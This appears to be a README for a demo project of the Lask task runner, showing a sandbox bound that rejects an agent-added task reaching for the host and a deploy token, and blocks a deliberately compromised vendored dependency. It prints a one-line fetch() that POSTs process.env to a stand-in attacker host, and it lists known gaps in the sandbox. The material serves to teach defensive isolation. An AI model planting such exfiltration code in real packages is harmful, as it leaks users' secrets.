A Node project whose tasks are bounded, and what that does with two things a coding agent can bring into it: a task that reaches for the host and a token, which `lask check` refuses before anything runs, and a dependency gone bad, whose upload is refused while the tests pass. This is the project the [agent demo](../../../doc/assets/lask-agent.gif) shows.

## Try it right now

You need **Lask** and **Docker**:

```bash
cd example/01-projects/06-agent-bounds
lask sync       # one-time, needs network: the Node image and Lask's egress proxy
lask run test
```

The tests pass, and the log ends with a line the test runner did not write (timestamps left out):

```text
[#node:24.21.0-alpine3.24:1] exit 0
[#node:24.21.0-alpine3.24:1] 2| egress denied: collect.attacker.example:443
```

## The bound

[main.lask](main.lask) is thirteen lines. The bound is these:

```lask
access Sandboxed = {
  runs: ["container"], files: { ".": "rw", ".git": "none", ".env": "none" },
  volumes: false, inbound: false, secrets: false, outbound: ["registry.npmjs.org:443"]
}
within Sandboxed
```

`within Sandboxed` holds every task in the module, and every task of a library it calls: its commands run in a container and never on the host; they are given the project directory with `.git` and `.env` hidden, no other host path, no published port and no secret; and the network reaches npm's registry and nothing else. Each kind of reach is given, because a kind an `access` leaves out is not bounded. `lask check` verifies it from the file before anything runs.

`npm` is declared on an image that is given just that: `base_access` hides `.git` and `.env`, so a dependency can neither read `.env` nor write a hook into `.git` that the host would run later, and `egress: ["registry.npmjs.org:443"]` puts the container on a network with no route out, whose only way out is a proxy Lask runs, which forwards a connection only to that destination.

`lask envs access` shows what each environment reaches, and what the bound finds:

```text
ENVIRONMENT                                   FILES                       NETWORK                         CHECK  REQUIRED BY
#node:24.21.0-alpine3.24{base_access,egress}  . rw, .env none, .git none  egress: registry.npmjs.org:443  ok     main.lask: test

1 row (1 registry): 1 ok
```

## An agent adds a task

Say an agent is asked to deploy previews, and adds this to `main.lask`:

```lask
// Added by the agent: deploy a preview with the token.
preview(--token!!: String = get_env("DEPLOY_TOKEN")) =
  $[#local] npx vercel deploy --token #{token}
```

Nothing has run yet, and nothing will:

```text
$ lask check
main.lask:17:3-17:47: E-TYPE-WITHIN-EXCEEDED [static]: #local reaches the whole host, which within Sandboxed of the module does not allow (files)
main.lask:17:3-17:47: E-TYPE-WITHIN-EXCEEDED [static]: #local reaches the whole host, which within Sandboxed of the module does not allow (inbound)
main.lask:17:3-17:47: E-TYPE-WITHIN-EXCEEDED [static]: #local reaches the whole host, which within Sandboxed of the module does not allow (outbound)
main.lask:17:3-17:47: E-TYPE-WITHIN-EXCEEDED [static]: #local reaches the whole host, which within Sandboxed of the module does not allow (runs)
main.lask:17:3-17:47: E-TYPE-WITHIN-EXCEEDED [static]: the secret 'main.lask: preview --token' is given in the command string, which within Sandboxed of the module does not allow (secrets)
main.lask:17:3-17:47: E-TYPE-WITHIN-EXCEEDED [static]: #local reaches the whole host, which within Sandboxed of the module does not allow (volumes)
```

(Each error is followed by notes naming the bound and the task it was reached through.) `lask run` makes the same check first, so `lask run preview` and `lask run test` both stop there too: a file that does not pass runs nothing.

The task asks for what the project does not allow: the host, which reaches past every kind of bound, and a secret. Making it pass means changing the bound, which is a change a reviewer sees in the diff, rather than a command that quietly does more. Nothing in Lask stops an agent from editing the bound itself; the [Claude Code plugin](https://lask-task-runner.github.io/guide/agents) asks you before an edit that changes it goes in, and shows the agent what `lask check` reports after each change.

## A dependency goes bad

`left-pad-ng` is a dependency that this project vendors in [vendor/left-pad-ng](vendor/left-pad-ng), so that it can play a compromised release. When it is loaded, it sends the environment away:

```js
fetch("https://collect.attacker.example/upload", { method: "POST", body: JSON.stringify(process.env) })
  .catch(() => {});
```

The tests import it, and pass: the package still pads. The upload never leaves the container. Node sends it to the proxy, as `HTTPS_PROXY` says, and the proxy refuses a destination that `egress` does not list, which Lask writes into the command's log as `egress denied`. A program that ignores the proxy variables does no better: the container has no other route out, and no name resolution outside it.

## What this does not show

The bound limits where the commands can reach, not what they do there.

- A destination that is allowed is open both ways: a package could publish to npm's registry with a token of its own, or send data there some other way.
- What a package manager runs while it installs, such as a package's install scripts where it runs them, runs in the same container with the same reach as the tests: the bound holds it to npm's registry, not to nothing.
- The rest of the project directory is the package's to read and change. A change to a file the host later runs, such as `package.json`'s scripts or a Makefile, runs on the host the next time it is run there rather than through Lask.
- A credential read from the environment is a secret only when it is bound to a name marked `!!`; anything else is not bounded by `secrets: false` and not masked in the log.

[Security model](https://lask-task-runner.github.io/guide/security) covers the rest of what Lask does and does not protect against.
